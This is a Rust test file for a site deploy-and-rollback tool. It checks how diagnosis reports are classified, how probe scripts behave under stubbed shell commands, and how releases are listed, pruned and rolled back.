async fn a_release_that_misses_the_socket_goes_back_while_postgresql_answers() {
    let counts = r#""max_connections":100,"backends":25"#;
    let silent = HEALTHY.replace(counts, r#""max_connections":null,"backends":null"#);
    assert_ne!(silent, HEALTHY);
    for (report, folder, goes_back) in [
        (HEALTHY, "/tmp", true),
        (HEALTHY, "/var/run/postgresql", true),
        (&silent, "/tmp", true),
        (&silent, "/var/run/postgresql", false),
    ] {
        let line = format!(r#"["dial unix {folder}/.s.PGSQL.5432: connect: no such file or directory"]"#);
        let runner = fake_server();
        runner.on_key("site.diagnose", FakeResponse::ok().stdout(report.replace("[]", &line)));
        let outcome = run_deploy(&agent_plan(), &runner, &FakeHealthChecker::always(503), &mut |_| {}).await;
        let as_expected = if goes_back {
            matches!(outcome, DeployOutcome::RolledBack { .. })
        } else {
            matches!(outcome, DeployOutcome::ServerProblem { .. })
        };
        assert!(as_expected, "{folder}: {outcome:?}");
    }
}

#[tokio::test(start_paused = true)]
async fn a_manual_rollback_checks_and_diagnoses_the_chosen_release() {
    let runner = fake_server();
    runner.on_key(
        "site.diagnose",
        FakeResponse::ok().stdout(HEALTHY.replace("true", "false")),
    );
    let plan = RollbackPlan::new(&server("sokmo"), site(Runtime::Rust), NEW, fast()).unwrap();
    let outcome = run_rollback(&plan, &runner, &FakeHealthChecker::always(503), &mut |_| {}).await;
    assert!(matches!(
        outcome,
        RollbackOutcome::Failed {
            restored_healthy: Some(false),
            cause: Cause::Server(_),
            switched: true,
            ..
        }
    ));
}

/// The words of the clients of MariaDB are also those of other programs.
#[tokio::test(start_paused = true)]
async fn a_release_that_misses_its_cache_goes_back_while_the_database_answers() {
    for database in ["mysql", "mariadb"] {
        let report = HEALTHY.replacen('{', &format!(r#"{{"database":"{database}","#), 1);
        for (line, goes_back) in [
            ("Can't connect to server on 127.0.0.1:6379", true),
            // The number of the request, not the port.
            ("Request 3306: Can't connect to server on 127.0.0.1:6379", true),
            ("Connection refused at 127.0.0.1:6379 after 3306 ms", true),
            // A part of the address.
            ("Can't connect to server on [2001:db8:3306::1]:6379", true),
            ("Can't connect to server on '[2001:db8::1]:3306' (111)", false),
            (
                "Can't connect to server on 127.0.0.1:6379, the data is on db:3306",
                true,
            ),
            (
                "Can't connect to server on 127.0.0.1:6379 (Connection refused), the data is on db:3306",
                true,
            ),
            ("Can't connect to server on db.internal, port 3306 (111)", false),
            ("Can't connect to server on 'db.internal' port 3306", false),
            ("Can't connect to server on db.internal, port 6379 after 3306 ms", true),
            ("Can't connect to server on '127.0.0.1:3306' (111)", false),
            (
                "ERROR 2002 (HY000): Can't connect to server on '127.0.0.1' (111)",
                false,
            ),
        ] {
            let runner = fake_server();
            let report = report.replace("[]", &format!(r#"["{line}"]"#));
            runner.on_key("site.diagnose", FakeResponse::ok().stdout(report));
            let outcome = run_deploy(&agent_plan(), &runner, &FakeHealthChecker::always(503), &mut |_| {}).await;
            let as_expected = if goes_back {
                matches!(outcome, DeployOutcome::RolledBack { .. })
            } else {
                matches!(outcome, DeployOutcome::ServerProblem { .. })
            };
            assert!(as_expected, "{database}, {line}: {outcome:?}");
        }
    }
}

/// The app server of a pair has no PostgreSQL, and that is no reason to keep a broken release.
#[tokio::test(start_paused = true)]
async fn a_database_on_another_server_never_keeps_a_broken_release() {
    let stopped = HEALTHY.replace(r#""postgres": {"active":true"#, r#""postgres": {"active":false"#);
    assert_ne!(stopped, HEALTHY);
    for postgres_here in [true, false] {
        let options = DeployOptions {
            postgres_here,
            ..fast()
        };
        let plan = DeployPlan::new(&server("sokmo"), site(Runtime::Rust), release(NEW), options).unwrap();
        let runner = fake_server();
        runner.on_key("site.diagnose", FakeResponse::ok().stdout(stopped.as_str()));
        let outcome = run_deploy(&plan, &runner, &FakeHealthChecker::always(500), &mut |_| {}).await;
        let as_expected = if postgres_here {
            matches!(outcome, DeployOutcome::ServerProblem { .. })
        } else {
            matches!(
                outcome,
                DeployOutcome::RolledBack {
                    cause: Cause::App(_),
                    ..
                }
            )
        };
        assert!(as_expected, "{outcome:?}");
    }
}

/// The part of the probe that a site without PostgreSQL on its server gets.
#[test]
fn a_site_without_postgresql_here_is_not_asked_about_it() {
    let script = diagnosis::script(
        &site(Runtime::Rust),
        diagnosis::DatabasePlace::Elsewhere,
        Some(1234),
        None,
        false,
    );
    let stubs = r#"
systemctl() {
    test "$1" = show || exit 9
    for unit do :; done
    printf 'Id=%s\nActiveState=active\nSubState=running\nResult=success\nNRestarts=0\nExecMainStatus=0\n' "$unit"
}
awk() {
    test "${2:-}" = /proc/meminfo || return 1
    printf 'MemTotal: 1000\nMemAvailable: 500\nSwapTotal: 0\nSwapFree: 0\n'
}
pg_lsclusters() { exit 9; }
runuser() { exit 9; }
df() { printf 'Avail Use%% Mounted on\n999999999 20%% /\n'; }
journalctl() { :; }
"#;
    let out = std::process::Command::new("sh")
        .arg("-c")
        .arg(format!("{stubs}\n{script}"))
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let report = crate::Diagnosis::from_report(&String::from_utf8_lossy(&out.stdout)).unwrap();
    assert_eq!(crate::classify(&report), Cause::Unknown);
}

/// The live release can have its own trouble, which is no reason against the next one.
#[test]
fn the_diagnosis_of_a_trial_asks_nothing_about_the_live_site() {
    let ask = |trial| {
        let place = diagnosis::DatabasePlace::Elsewhere;
        let script = diagnosis::script(&site(Runtime::Php), place, Some(1234), Some(5), trial);
        let stubs = r#"
systemctl() { for unit do :; done; echo "$unit" >&2; }
awk() { :; }
df() { :; }
journalctl() { echo "$*" >&2; }
"#;
        let out = std::process::Command::new("sh")
            .arg("-c")
            .arg(format!("{stubs}\n{script}"))
            .output()
            .unwrap();
        String::from_utf8(out.stderr).unwrap()
    };
    assert_eq!(
        ask(true),
        "example-com_trial.service\n\
         --since=@5 --no-pager -q -o cat -n 40 _UID=1234 _SYSTEMD_UNIT=example-com_trial.service\n"
    );
    assert!(!ask(false).contains("_trial"));
}

#[test]
fn root_probes_use_the_site_uid_cluster_mount_and_switch_time() {
    let stubs = r#"
id() { test "$*" = "-u site_1" && echo 1234; }
systemctl() {
    if [ "$1" = is-active ]; then
        test "$2" = postgresql@18-main.service && echo inactive
        return 3
    fi
    for unit do :; done
    printf 'Id=%s\nActiveState=active\nSubState=running\nResult=success\nNRestarts=0\nExecMainStatus=0\n' "$unit"
}
awk() {
    case "${2:-}" in
        /proc/meminfo) printf 'MemTotal: 1000\nMemAvailable: 500\nSwapTotal: 0\nSwapFree: 0\n' ;;
        */memory.events) return 1 ;;
        *) command awk "$@" ;;
    esac
}
pg_lsclusters() { echo '18 main 5432 down postgres /data /var/log/postgresql/log'; }
df() {
    test "$*" = "-B1 --output=avail,pcent,target -- / /home /data" || exit 1
    printf 'Avail Use%% Mounted on\n999999999 20%% /\n999999999 20%% /\n999999999 40%% /data\n'
}
journalctl() {
    test "$*" = "--since=@12345 --no-pager -q -o cat -n 40 _UID=1234 _SYSTEMD_UNIT=example-com-web.service" && echo 'site log'
}
"#;
    let script = diagnosis::script(
        &site(Runtime::Rust),
        diagnosis::DatabasePlace::Postgresql,
        None,
        Some(12345),
        false,
    );
    let out = std::process::Command::new("sh")
        .arg("-c")
        .arg(format!("{stubs}\n{script}"))
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let report = crate::Diagnosis::from_report(&String::from_utf8_lossy(&out.stdout)).unwrap();
    assert!(
        matches!(crate::classify(&report), Cause::Server(items) if items[0].message == "PostgreSQL is not running")
    );
    let data = serde_json::to_value(report).unwrap();
    assert_eq!(
        data["postgres"],
        serde_json::json!({"active":false,"max_connections":null,"backends":null,"site_connections":null})
    );
    assert_eq!(data["app_log"][0], "site log");
    assert_eq!(data["workers"][0]["Id"], "example-com-worker@1.service");
    assert_eq!(data["disks"][1]["mount"], "/data");
    assert_eq!(data["oom_kills"]["web"], 0);
}

async fn inventory(lab: &Lab) -> Vec<String> {
    let command = list_releases(&server("ubuntu"), lab.site(Runtime::Rust)).unwrap();
    let mut running = lab.runner().run(&command).await.unwrap();
    let mut names = Vec::new();
    while let Some(line) = running.next_line().await {
        names.push(line.text);
    }
    assert!(running.wait().await.unwrap().success());
    assert_eq!(names.pop().as_deref(), Some("end"));
    names
}

#[tokio::test]
async fn one_command_lists_the_releases_of_several_sites() {
    let labs = [Lab::new("list-a"), Lab::new("list-gone"), Lab::new("list-b")];
    let health = FakeHealthChecker::always(200);
    let mut sites = Vec::new();
    for (lab, id) in labs.iter().zip([7, 8, 9]) {
        let release = lab.artifact(&sha(id), Runtime::Rust, true);
        let plan = lab.plan(Runtime::Rust, release, fast());
        assert!(matches!(
            run_deploy(&plan, &lab.runner(), &health, &mut |_| {}).await,
            DeployOutcome::Succeeded { .. }
        ));
        sites.push(SiteTarget {
            id: id as u64,
            database: crate::database::database_name(id as u64),
            ..lab.site(Runtime::Rust)
        });
    }
    std::fs::remove_dir_all(labs[1].root.join("site")).unwrap();
    let command = list_releases_of(&server("ubuntu"), sites).unwrap();
    let mut running = labs[0].runner().run(&command).await.unwrap();
    let mut lines = Vec::new();
    while let Some(line) = running.next_line().await {
        if line.stream == OutputStream::Stdout {
            lines.push(line.text);
        }
    }
    assert!(running.wait().await.unwrap().success());
    let (first, last) = (sha(7), sha(9));
    assert_eq!(lines, ["site 7", &first, "end", "site 8", "site 9", &last, "end"]);
}

#[tokio::test]
async fn builds_of_a_commit_keep_their_own_files_through_retries_and_both_rollbacks() {
    let lab = Lab::new("rebuild");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let deploy = |id| {
        let mut release = lab.artifact(&format!("files-{id}"), Runtime::Rust, true);
        release.sha = NEW.to_owned();
        release.build_id = Some(id);
        lab.plan(Runtime::Rust, release, fast())
    };
    let first = deploy(41);
    let second = deploy(42);
    let files = || std::fs::read_to_string(lab.root.join("site/current/public/build/app.js")).unwrap();
    for (id, plan) in [(41, &first), (42, &second)] {
        assert!(matches!(
            run_deploy(plan, &runner, &health, &mut |_| {}).await,
            DeployOutcome::Succeeded { .. }
        ));
        assert_eq!(files(), format!("files-{id}"));
        assert_eq!(lab.current(), format!("releases/{NEW}-{id}"));
        assert_eq!(
            std::fs::read_to_string(lab.root.join("site/current/.sokmo-release")).unwrap(),
            format!("{NEW}-{id}\n")
        );
    }
    std::fs::remove_file(lab.root.join("artifacts/files-42.tar.gz")).unwrap();
    assert!(matches!(
        run_deploy(&second, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Succeeded { previous: None, .. }
    ));
    let rollback = RollbackPlan::new(&server("ubuntu"), lab.site(Runtime::Rust), &format!("{NEW}-41"), fast()).unwrap();
    assert!(matches!(
        run_rollback(&rollback, &runner, &health, &mut |_| {}).await,
        RollbackOutcome::Succeeded { .. }
    ));
    assert_eq!(files(), "files-41");
    assert!(
        matches!(run_deploy(&second, &runner, &FakeHealthChecker::always(500), &mut |_| {}).await,
        DeployOutcome::RolledBack { restored, .. } if restored == format!("{NEW}-41"))
    );
    assert_eq!(files(), "files-41");

    std::fs::write(
        lab.root.join(format!("site/releases/{NEW}-42/.sokmo-release")),
        format!("{NEW}-41\n"),
    )
    .unwrap();
    let wrong = RollbackPlan::new(&server("ubuntu"), lab.site(Runtime::Rust), &format!("{NEW}-42"), fast()).unwrap();
    assert!(matches!(
        run_rollback(&wrong, &runner, &health, &mut |_| {}).await,
        RollbackOutcome::Failed { switched: false, .. }
    ));
    assert!(matches!(
        run_deploy(&second, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Failed { step: "download", .. }
    ));
    assert_eq!(files(), "files-41");
    assert_eq!(inventory(&lab).await, [format!("{NEW}-41")]);
}

#[tokio::test]
async fn legacy_and_rebuilt_folders_share_one_prune_order_and_protect_the_previous_release() {
    let lab = Lab::new("mixed");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let mut legacy = lab.artifact(NEW, Runtime::Rust, true);
    let plan = lab.plan(Runtime::Rust, legacy.clone(), fast());
    assert!(matches!(
        run_deploy(&plan, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Succeeded { .. }
    ));
    legacy.artifact_url = None;
    let cached = lab.plan(Runtime::Rust, legacy, fast());
    assert!(matches!(
        run_deploy(&cached, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Succeeded { .. }
    ));
    for id in 1..=5 {
        let mut release = lab.artifact(NEW, Runtime::Rust, true);
        release.build_id = Some(id);
        let plan = lab.plan(Runtime::Rust, release, fast());
        assert!(matches!(
            run_deploy(&plan, &runner, &health, &mut |_| {}).await,
            DeployOutcome::Succeeded { .. }
        ));
        if id == 4 {
            let restore = RollbackPlan::new(&server("ubuntu"), lab.site(Runtime::Rust), NEW, fast()).unwrap();
            assert!(matches!(
                run_rollback(&restore, &runner, &health, &mut |_| {}).await,
                RollbackOutcome::Succeeded { .. }
            ));
            // Simulate a clock change that puts the release needed for automatic rollback last.
            std::fs::File::open(lab.root.join("site/current/.sokmo-release"))
                .unwrap()
                .set_modified(UNIX_EPOCH)
                .unwrap();
        }
    }
    assert_eq!(inventory(&lab).await.len(), 6);
    assert!(lab.releases().contains(&NEW.to_owned()));
    assert_eq!(lab.current(), format!("releases/{NEW}-5"));
    let restore = RollbackPlan::new(&server("ubuntu"), lab.site(Runtime::Rust), &format!("{NEW}-1"), fast()).unwrap();
    assert!(matches!(
        run_rollback(&restore, &runner, &health, &mut |_| {}).await,
        RollbackOutcome::Succeeded { .. }
    ));
    let kept = inventory(&lab).await;
    assert_eq!(kept.len(), 5);
    assert_eq!(kept[0], format!("{NEW}-1"));
    assert!(!lab.releases().contains(&NEW.to_owned()));
}

#[test]
fn release_folders_only_accept_a_commit_and_an_optional_decimal_build_id() {
    for suffix in [
        "-",
        "-0",
        "-01",
        "-1-2",
        "-+1",
        "-18446744073709551616",
        "-../1",
        "-1\n",
    ] {
        assert!(parse_release_folder(&format!("{NEW}{suffix}")).is_err());
    }
    assert_eq!(parse_release_folder(NEW).unwrap(), (NEW, None));
    assert_eq!(parse_release_folder(&format!("{NEW}-1")).unwrap(), (NEW, Some(1)));
    assert!(validate_sha(&format!("{NEW}-1")).is_err());
}

#[tokio::test]
async fn an_interrupted_manual_switch_is_distinct_from_a_missing_target() {
    let runner = FakeRunner::new();
    runner.on_key(
        "deploy.switch",
        FakeResponse::exit(255).stdout(format!("sokmo:previous={NEW}-42")),
    );
    let plan = RollbackPlan::new(&server("sokmo"), site(Runtime::Rust), &format!("{NEW}-41"), fast()).unwrap();
    assert!(matches!(
        run_rollback(&plan, &runner, &FakeHealthChecker::always(200), &mut |_| {}).await,
        RollbackOutcome::Failed {
            switched: false,
            interrupted: true,
            ..
        }
    ));
}
